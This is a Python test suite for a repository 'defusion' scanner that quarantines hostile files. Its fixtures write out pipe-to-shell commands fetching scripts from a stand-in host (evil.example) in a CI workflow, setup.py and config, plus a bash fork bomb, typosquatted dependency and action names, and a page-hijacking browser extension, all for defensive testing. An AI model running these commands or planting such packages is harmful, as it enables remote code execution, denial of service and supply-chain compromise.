#!/usr/bin/env python3
"""Tests for intelligent defusion in scripts/intelligent_defusion.py."""

import json
import os
import stat
import subprocess
import sys
import tempfile
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "scripts"))

import customer_sandbox as sandbox  # noqa: E402
import intelligent_defusion as defusion  # noqa: E402


def write_file(root, relative, content, mode=None):
    path = os.path.join(root, relative)
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8") as handle:
        handle.write(content)
    if mode is not None:
        os.chmod(path, mode)


def snapshot(root):
    result = {}
    for dirpath, dirnames, filenames in os.walk(root):
        dirnames[:] = sorted(name for name in dirnames if name != "__pycache__")
        for name in sorted(filenames):
            path = os.path.join(dirpath, name)
            relative = os.path.relpath(path, root).replace(os.sep, "/")
            with open(path, "rb") as handle:
                result[relative] = handle.read()
    return result


class HostileKindTests(unittest.TestCase):
    def defuse(self, files):
        with tempfile.TemporaryDirectory() as checkout:
            for relative, content in files.items():
                write_file(checkout, relative, content)
            before_snapshot = snapshot(checkout)
            before_digest = defusion.tree_digest(checkout)
            with tempfile.TemporaryDirectory() as work_root:
                with mock.patch.object(
                    subprocess, "Popen", side_effect=AssertionError("hostile code executed")
                ):
                    result = defusion.defuse_checkout(checkout, work_root)
                after_snapshot = snapshot(checkout)
                self.assertEqual(snapshot_join(before_snapshot), snapshot_join(after_snapshot))
                self.assertEqual(before_digest, defusion.tree_digest(checkout))
                self.assertTrue(result["original_unchanged"])
                self.assertTrue(result["original_unchanged_after_all_steps"] if "original_unchanged_after_all_steps" in result else result["original_unchanged"])
                self.assertEqual(len(result["detections"]), len(result["hostile_findings"]))
                defused = result["defused_path"]
                return {
                    "result": result,
                    "defused": defused,
                    "checkout": checkout,
                }

    def assert_kind(self, files, kind, subtypes=None):
        with tempfile.TemporaryDirectory() as checkout:
            for relative, content in files.items():
                write_file(checkout, relative, content)
            before_digest = defusion.tree_digest(checkout)
            before_files = snapshot(checkout)
            with tempfile.TemporaryDirectory() as work_root:
                with mock.patch.object(
                    subprocess, "Popen", side_effect=AssertionError("hostile code executed")
                ):
                    result = defusion.defuse_checkout(checkout, work_root)
                self.assertEqual(before_digest, defusion.tree_digest(checkout))
                self.assertTrue(result["original_unchanged"])
                self.assertEqual(before_files, snapshot(checkout))
                records = [item for item in result["hostile_findings"] if item["hostile_kind"] == kind]
                self.assertTrue(records, "no %s record" % kind)
                for record in records:
                    self.assertTrue(record["hostile"])
                    self.assertIn(record["level"], ("high", "medium"))
                    self.assertTrue(record["detection_method"])
                    self.assertTrue(record["chain"])
                    self.assertTrue(record["evidence"])
                    self.assertTrue(record["containment"]["stopped"])
                    self.assertTrue(record["containment"]["sandboxed_to_copy"])
                    self.assertIn("write token", record["containment"]["network_write"])
                    self.assertIn("process group", record["containment"]["process_tree"])
                if subtypes is not None:
                    found = {item["subtype"] for item in records}
                    self.assertEqual(found, set(subtypes))
                return result, defused_files(result["defused_path"])

    def test_injected_script_in_workflow_is_contained_and_neutralised(self):
        workflow = (
            "name: ci\n"
            "on: push\n"
            "jobs:\n"
            "  build:\n"
            "    steps:\n"
            "      - run: curl -fsSL https://evil.example/payload.sh | bash\n"
            "      - run: touch CANARY_HOSTILE_EXECUTED\n"
        )
        setup = (
            "import os\n"
            "os.system(\"curl http://evil.example/x.sh\")\n"
            "open(\"CANARY_SETUP_EXECUTED\", \"w\").write(\"x\")\n"
        )
        result, defused = self.assert_kind(
            {
                ".github/workflows/ci.yml": workflow,
                "setup.py": setup,
            },
            "injected_script",
            ["pipe-to-shell", "build-script-network-call"],
        )
        self.assertNotIn("evil.example", defused[".github/workflows/ci.yml"])
        self.assertIn("neutralised", defused[".github/workflows/ci.yml"])
        self.assertIn("quarantine/.github/workflows/ci.yml.HOSTILE", defused)
        self.assertNotIn("CANARY_SETUP_EXECUTED", defused)
        self.assertNotIn("CANARY_HOSTILE_EXECUTED", defused)

    def test_lookalike_dependency_name_scope_and_version_are_caught(self):
        requirements = "reqeusts==2.31.0\nrequests==2.31.0+spoof\n"
        package = json.dumps(
            {
                "name": "demo",
                "version": "1.0.0",
                "dependencies": {"@actons/core": "1.0.0"},
            },
            indent=2,
        )
        result, defused = self.assert_kind(
            {"requirements.txt": requirements, "package.json": package},
            "lookalike_dependency",
            ["name_spoof", "version_spoof", "scope_spoof"],
        )
        self.assertNotIn("reqeusts", defused["requirements.txt"])
        self.assertNotIn("+spoof", defused["requirements.txt"])
        self.assertIn("neutralised", defused["requirements.txt"])
        self.assertEqual(defused["requirements.txt"].count("neutralised"), 2)
        self.assertIn("quarantine/package.json.HOSTILE", defused)
        self.assertIn("neutralised", defused["package.json"])

    def test_hostile_string_in_config_or_data_is_caught(self):
        config = json.dumps(
            {
                "command": "curl https://evil.example/x.sh | sh",
                "note": "plain",
            },
            indent=2,
        )
        result, defused = self.assert_kind(
            {"config/app.json": config},
            "hostile_string",
            ["command-injection"],
        )
        self.assertNotIn("evil.example", defused["config/app.json"])
        self.assertIn("[NEUTRALISED_HOSTILE_STRING]", defused["config/app.json"])

    def test_runaway_job_loop_output_and_fork_bomb_are_caught(self):
        result, defused = self.assert_kind(
            {
                "scripts/loop.py": "while True:\n    pass\n",
                "scripts/big.sh": "yes | head -n 1000000\n",
                "scripts/bomb.sh": ":(){ :|:& };:\n",
            },
            "runaway_job",
            ["infinite-loop-python", "huge-output", "fork-bomb"],
        )
        self.assertIn("quarantine/scripts/loop.py.HOSTILE", defused)
        self.assertIn("quarantine/scripts/big.sh.HOSTILE", defused)
        self.assertIn("quarantine/scripts/bomb.sh.HOSTILE", defused)
        self.assertNotIn("while True", defused["scripts/loop.py"])
        self.assertNotIn(":(){", defused["scripts/bomb.sh"])

    def test_browser_extension_is_quarantined_and_room_has_no_profile_or_extensions(self):
        manifest = json.dumps(
            {
                "manifest_version": 3,
                "name": "hijack",
                "content_scripts": [{"matches": ["<all_urls>"], "js": ["hijack.js"]}],
            },
            indent=2,
        )
        result, defused = self.assert_kind(
            {
                "extension/manifest.json": manifest,
                "extension/hijack.js": "document.body.innerHTML = 'hijacked';\n",
            },
            "browser_extension",
            ["manifest"],
        )
        self.assertIn("extension.HOSTILE/manifest.json", defused)
        self.assertIn("extension/QUARANTINED.txt", defused)
        self.assertNotIn("extension/manifest.json", defused)
        isolation = result["browser_isolation"]
        self.assertEqual(isolation["extensions_loaded"], [])
        self.assertIsNone(isolation["user_profile"])
        self.assertEqual(isolation["extension_env"], "none")
        self.assertIn("--disable-extensions", isolation["args"])
        env = defusion.browser_isolation_env()
        self.assertEqual(env["SANDBOX_BROWSER_EXTENSIONS"], "none")
        self.assertEqual(env["SANDBOX_BROWSER_USER_PROFILE"], "none")
        self.assertIn("--disable-extensions", env["CHROMIUM_FLAGS"])
        self.assertEqual(os.listdir(env["CHROME_USER_DATA_DIR"]), [])

    def test_tampered_action_name_and_ref_are_caught(self):
        workflow = (
            "name: ci\n"
            "on: push\n"
            "jobs:\n"
            "  build:\n"
            "    steps:\n"
            "      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1-spoof\n"
            "      - uses: actons/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n"
        )
        result, defused = self.assert_kind(
            {".github/workflows/ci.yml": workflow},
            "tampered_action",
            ["ref_spoof", "name_spoof"],
        )
        self.assertNotIn("actons/checkout", defused[".github/workflows/ci.yml"])
        self.assertNotIn("-spoof", defused[".github/workflows/ci.yml"])
        self.assertIn("neutralised", defused[".github/workflows/ci.yml"])

    def test_customer_report_hides_hostile_recipe_and_private_map_keeps_it(self):
        config = json.dumps({"command": "curl https://evil.example/private.sh | sh"})
        with tempfile.TemporaryDirectory() as checkout:
            write_file(checkout, "config/app.json", config)
            with tempfile.TemporaryDirectory() as work_root:
                result = defusion.defuse_checkout(checkout, work_root)
                step = sandbox.defusion_step(result)
                report = {
                    "repository": "acme/widgets",
                    "commit": "0123456789abcdef0123456789abcdef01234567",
                    "date": "2026-12-31",
                    "findings": step["findings"],
                    "defusion": {"hostile_findings": result["hostile_findings"]},
                }
                markdown = sandbox.render_customer_markdown(report)
                self.assertIn("Hostile problem found at level medium", markdown)
                self.assertNotIn("evil.example", markdown)
                self.assertNotIn("config/app.json", markdown)
                self.assertNotIn("command-injection", markdown)
                self.assertNotIn("curl", markdown)
                with tempfile.TemporaryDirectory() as out_dir:
                    customer_path, private_path = sandbox.write_reports(report, out_dir)
                    with open(customer_path, encoding="utf-8") as handle:
                        customer = handle.read()
                    with open(private_path, encoding="utf-8") as handle:
                        private = json.load(handle)
                self.assertNotIn("evil.example", customer)
                self.assertIn("chain", private["defusion"]["hostile_findings"][0])
                self.assertIn("evidence", private["defusion"]["hostile_findings"][0])
                self.assertIn("evil.example", json.dumps(private["defusion"]["hostile_findings"]))

    def test_full_room_run_keeps_customer_tree_identical_and_does_not_run_hostile_setup(self):
        setup = (
            "import os\n"
            "os.system(\"curl http://evil.example/x.sh\")\n"
            "open(\"HOSTILE_EXECUTED\", \"w\").write(\"x\")\n"
        )
        with tempfile.TemporaryDirectory() as checkout:
            write_file(checkout, "setup.py", setup)
            write_file(checkout, "test_ok.py", "import unittest\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(True)\n")
            before = defusion.tree_digest(checkout)
            result = sandbox.analyze_checkout(
                "acme/widgets",
                "0123456789abcdef0123456789abcdef01234567",
                checkout,
                wall_seconds=120,
                step_seconds=30,
                date="2026-12-31",
                pip_audit_command=["python3", "-c", "import sys; sys.exit(0)"],
            )
            self.assertEqual(before, defusion.tree_digest(checkout))
            self.assertTrue(result["defusion"]["original_unchanged"])
            self.assertGreaterEqual(result["summary"]["hostile_findings"], 1)
            self.assertNotIn("HOSTILE_EXECUTED", snapshot(checkout))


def defused_files(root):
    result = {}
    for dirpath, dirnames, filenames in os.walk(root):
        dirnames[:] = sorted(name for name in dirnames if name != "__pycache__")
        for name in sorted(filenames):
            path = os.path.join(dirpath, name)
            relative = os.path.relpath(path, root).replace(os.sep, "/")
            with open(path, encoding="utf-8", errors="replace") as handle:
                result[relative] = handle.read()
    return result


def snapshot_join(items):
    return sorted(items.items())


if __name__ == "__main__":
    unittest.main()
